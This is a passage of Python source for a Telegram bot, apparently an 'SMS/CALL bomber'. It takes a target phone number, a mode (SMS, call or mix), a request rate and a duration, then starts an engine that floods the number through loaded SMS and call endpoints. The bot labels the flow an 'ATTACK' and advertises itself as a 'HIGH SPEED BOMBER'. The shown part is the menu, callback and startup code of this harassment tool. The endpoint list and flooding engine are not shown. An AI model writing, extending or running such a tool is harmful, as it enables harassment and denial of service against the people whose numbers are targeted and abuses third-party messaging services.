        "<code>919876543210</code>\n\n"
        f"🎚 {engine.speed_name} · {engine.rps}/s",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
            InlineKeyboardButton(text=sc("🎚 speed"), callback_data="speed_menu"),
            InlineKeyboardButton(text=sc("✕ cancel"), callback_data="menu"),
        ]]),
    )


@dp.message(F.text == sc("⚡ SMS"))
async def btn_sms(m: Message):
    await ask_number(m, "sms")


@dp.message(F.text == sc("📞 CALL"))
async def btn_call(m: Message):
    await ask_number(m, "call")


@dp.message(F.text == sc("🔥 MIX"))
async def btn_mix(m: Message):
    await ask_number(m, "mix")


@dp.message(F.text == sc("🎚 speed"))
async def btn_speed(m: Message):
    await say(m, 
        f"🎚 <b>speed</b>\nnow <b>{engine.speed_name} · {engine.rps}/s</b>\n\npick 👇",
        reply_markup=speed_kb(),
    )


@dp.message(F.text == sc("📊 stats"))
async def btn_stats(m: Message):
    if engine.running:
        engine.sample_rate()
        await say(m, live_text(), reply_markup=live_kb())
    else:
        await say(m, 
            "📊 <b>stats</b>\n\nidle",
            reply_markup=main_inline_kb(),
        )


@dp.message(F.text == sc("🧪 test api"))
async def btn_test(m: Message):
    await cmd_diag(m)


@dp.message(F.text == sc("📖 guide"))
async def btn_guide(m: Message):
    await say(m, guide_text(), reply_markup=main_reply_kb())


@dp.message(F.text == sc("🛑 stop"))
async def btn_stop(m: Message):
    if await engine.stop():
        await say(m, "🛑 stopped")
    else:
        await say(m, "no job running.")


# --- callbacks --------------------------------------------------------------
@dp.callback_query(F.data == "menu")
async def cb_menu(cb: CallbackQuery):
    await cb.answer()
    await safe_edit(cb, menu_text(), main_inline_kb())


@dp.callback_query(F.data == "stats")
async def cb_stats(cb: CallbackQuery):
    await cb.answer()
    if engine.running:
        engine.sample_rate()
        await safe_edit(cb, live_text(), live_kb())
    else:
        await safe_edit(cb, "📊 <b>stats</b>\n\nidle", main_inline_kb())


@dp.callback_query(F.data == "refresh")
async def cb_refresh(cb: CallbackQuery):
    await cb.answer()
    engine.sample_rate()
    await safe_edit(cb, live_text(), live_kb() if engine.running else None)


@dp.callback_query(F.data == "stop")
async def cb_stop(cb: CallbackQuery):
    ok = await engine.stop()
    await cb.answer(sc("stopped" if ok else "no job"))
    if ok:
        engine.sample_rate()
        await safe_edit(cb, summary_text(), main_inline_kb())


@dp.callback_query(F.data == "speed_menu")
async def cb_speed_menu(cb: CallbackQuery):
    await cb.answer()
    txt = f"🎚 <b>speed</b>\nnow <b>{engine.speed_name} · {engine.rps}/s</b>\n\npick 👇"
    if engine.running and isinstance(cb.message, Message):
        await cb.message.answer(sc(txt), reply_markup=speed_kb())
    else:
        await safe_edit(cb, txt, speed_kb())


@dp.callback_query(F.data.startswith("spd:"))
async def cb_speed_set(cb: CallbackQuery):
    try:
        _, name, rps = cb.data.split(":")
        rps = int(rps)
    except Exception:
        await cb.answer()
        return
    engine.set_speed(name, rps)
    await cb.answer(sc(f"speed {name} · {rps}/s"))
    await safe_edit(
        cb,
        f"🎚 <b>speed</b>\nnow <b>{engine.speed_name} · {engine.rps}/s</b>\n\npick 👇",
        speed_kb(),
    )


@dp.callback_query(F.data.startswith("mode:"))
async def cb_mode(cb: CallbackQuery):
    mode = cb.data.split(":", 1)[1]
    await cb.answer()
    user_state[cb.from_user.id] = {"step": "number", "mode": mode}
    label = {"sms": "SMS", "call": "CALL", "mix": "MIX"}.get(mode, "SMS")
    await safe_edit(
        cb,
        f"⚡ <b>{label} ATTACK</b>\n\n"
        "📱 number bhejo (country code)\n"
        "<code>919876543210</code>\n\n"
        f"🎚 {engine.speed_name} · {engine.rps}/s",
        InlineKeyboardMarkup(inline_keyboard=[[
            InlineKeyboardButton(text=sc("🎚 speed"), callback_data="speed_menu"),
            InlineKeyboardButton(text=sc("✕ cancel"), callback_data="menu"),
        ]]),
    )


@dp.callback_query(F.data.startswith("go:"))
async def cb_go(cb: CallbackQuery, bot: Bot):
    try:
        _, mode, sec = cb.data.split(":")
        sec = int(sec)
    except Exception:
        await cb.answer()
        return

    st = user_state.get(cb.from_user.id)
    if not st or not st.get("target"):
        await cb.answer(sc("send number first"), show_alert=True)
        return
    if engine.running:
        await cb.answer(sc("STOP first"), show_alert=True)
        return

    ok, err = await engine.start(st["target"], mode, engine.rps, sec, engine.speed_name)
    if not ok:
        await cb.answer(sc(err[:190]), show_alert=True)
        return

    user_state.pop(cb.from_user.id, None)
    await cb.answer(sc("started 🚀"))

    if isinstance(cb.message, Message):
        msg = await cb.message.answer(live_text(), reply_markup=live_kb())
        asyncio.create_task(live_updater(bot, msg.chat.id, msg.message_id))


# --- free text (number input) ----------------------------------------------
@dp.message(F.text)
async def on_text(m: Message):
    st = user_state.get(m.from_user.id)
    if st and st.get("step") == "number":
        num = re.sub(r"[^\d]", "", m.text or "")
        if not (7 <= len(num) <= 15):
            await say(m, "❌ bad number\ne.g. <code>919876543210</code>")
            return
        st["target"] = num
        st["step"] = "duration"
        await say(m, 
            f"📱 <b>{num}</b>\n\n⏱ time?",
            reply_markup=dur_kb(st["mode"]),
        )
        return
    await say(m, "menu 👇", reply_markup=main_reply_kb())


# ----------------------------------------------------------------------------
# main
# ----------------------------------------------------------------------------
async def housekeeping():
    """Har 30s garbage collect — 256MB container me memory saaf rehti hai."""
    import gc
    while True:
        await asyncio.sleep(30)
        try:
            gc.collect()
        except Exception:
            pass


async def main():
    global engine

    token = _load_token()
    if not token:
        print("ERROR: token.txt me bot token nahi mila.")
        return

    sms_eps, call_eps = load_services()
    providers = load_providers()
    engine = Engine(sms_eps, call_eps, providers)

    print(f"services: sms={len(engine.sms_eps)} call={len(engine.call_eps)} providers={len(providers)}")

    bot = make_bot(token)
    try:
        await bot.delete_webhook(drop_pending_updates=True)
    except Exception:
        pass
    try:
        await bot.set_my_commands([
            BotCommand(command="start", description=sc("Main menu")),
            BotCommand(command="speed", description=sc("Speed set")),
            BotCommand(command="stats", description=sc("Live stats")),
            BotCommand(command="stop", description=sc("Stop")),
            BotCommand(command="diag", description=sc("Test endpoints")),
            BotCommand(command="providers", description=sc("Provider status")),
            BotCommand(command="guide", description=sc("Guide")),
        ])
    except Exception:
        pass
    try:
        await bot.set_my_description(sc(
            "⚡ HIGH SPEED BOMBER\n👑 Sawan · @UR_SAVAN"
        ))
        await bot.set_my_short_description(sc("⚡ bomber · Sawan"))
    except Exception:
        pass

    hk = asyncio.create_task(housekeeping())
    try:
        while True:
            try:
                await dp.start_polling(bot)
                await asyncio.sleep(1)
            except asyncio.CancelledError:
                break
            except Exception as ex:
                print("polling error:", repr(ex)[:200])
                await asyncio.sleep(3)
                try:
                    await bot.delete_webhook(drop_pending_updates=True)
                except Exception:
                    pass
    finally:
        hk.cancel()
        await engine.stop()
        if engine.session and not engine.session.closed:
            await engine.session.close()
        await bot.session.close()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
    except Exception:
        traceback.print_exc()
